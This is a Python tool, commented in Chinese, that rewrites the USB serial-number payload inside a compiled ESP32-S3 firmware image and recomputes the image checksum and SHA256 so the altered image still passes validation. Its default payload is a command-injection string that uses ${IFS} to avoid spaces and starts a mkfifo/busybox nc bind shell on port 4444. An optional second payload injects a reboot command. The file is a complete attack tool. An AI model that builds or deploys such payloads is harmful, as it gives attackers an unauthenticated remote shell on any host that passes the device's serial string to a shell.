"""patch_payload.py — 在已编译的 ESP 镜像里原位替换 USB 序列号载荷(免编译,等效原包载荷槽写入)
用法:
  python -I patch_payload.py <app.bin> <输出.bin> --payload ";reboot;#"   # 诊断载荷
  python -I patch_payload.py <app.bin> <输出.bin> --main                  # 恢复94字节主载荷
原理: 载荷是 rodata 里的 Rust &str(UTF-8 原文,94字节)。新载荷必须 ≤94 字节,
     不足部分用 '#' 填充到 94 —— 载荷以 ';#' 结尾,shell 会注释掉其后所有填充,
     长度字段/胖指针完全不用动。替换后重算镜像校验和与尾部 SHA256。
约束: 无空格(${IFS}代替)、;开头、;#结尾、≤94字节(本固件槽位)。
验证: esptool --chip esp32s3 image-info <输出.bin> 应显示 checksum/hash 均 valid。
"""
import hashlib, struct, sys

MAIN = ';mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|/bin/busybox${IFS}nc${IFS}-l${IFS}-p${IFS}4444>/tmp/f;#'
SLOT = len(MAIN)  # 94

def patch(bin_path, out_path, new_payload):
    assert ' ' not in new_payload, '载荷不能有空格'
    assert new_payload.startswith(';') and new_payload.endswith(';#'), '载荷须;开头;#结尾'
    nb = new_payload.encode('ascii')
    assert len(nb) <= SLOT, f'载荷{len(nb)}字节超过槽位{SLOT}'
    padded = nb + b'#' * (SLOT - len(nb))
    data = bytearray(open(bin_path, 'rb').read())
    assert data[0] == 0xE9, '不是 ESP 镜像'
    # 定位槽位: 找主载荷原文;若已被改过,找 ';reboot;#' 等已知变体的填充形态
    idx = data.find(MAIN.encode('ascii'))
    if idx < 0:
        # 已被改过: 找已知短载荷 + '#' 填充至槽位长度的形态
        for probe in (b';reboot;#',):
            j = data.find(probe)
            if j >= 0 and data[j+len(probe):j+SLOT] == b'#' * (SLOT - len(probe)):
                idx = j
                break
        if idx < 0:
            raise SystemExit('找不到载荷槽位(既非主载荷也非已知诊断形态),请人工确认')
    data[idx:idx+SLOT] = padded
    # 重算 checksum(与 esptool 一致): 只累加 addr!=0 的段(排除PADDING段),
    # csum = 0xEF ^ XOR(段数据), 写在16字节对齐处, 其后32字节为 SHA256(头+段+对齐填充+checksum)
    nseg = data[1]
    off = 24
    csum = 0xEF
    for _ in range(nseg):
        addr, ln = struct.unpack_from('<II', data, off)
        off += 8
        if addr != 0:
            for b in data[off:off+ln]:
                csum ^= b
        off += ln
    # esptool align_file_position 的怪癖: 已16对齐时仍前进15字节(不是0)
    csum_pos = off + (15 - off % 16)
    assert csum_pos + 33 == len(data), f'布局异常: 段尾0x{off:x} 校验位0x{csum_pos:x} 总长0x{len(data):x}'
    data[csum_pos] = csum
    data[csum_pos+1:] = hashlib.sha256(bytes(data[:csum_pos+1])).digest()
    open(out_path, 'wb').write(bytes(data))
    print(f'槽位偏移: 0x{idx:x}')
    print(f'新载荷({len(nb)}字节,填充至{SLOT}): {padded.decode()}')
    print(f'输出: {out_path} ({len(data)}字节, checksum=0x{csum:02x})')

if __name__ == '__main__':
    if len(sys.argv) < 3:
        raise SystemExit(__doc__)
    if '--main' in sys.argv:
        payload = MAIN
    elif '--payload' in sys.argv:
        payload = sys.argv[sys.argv.index('--payload') + 1]
    else:
        raise SystemExit('需 --payload "..." 或 --main')
    patch(sys.argv[1], sys.argv[2], payload)
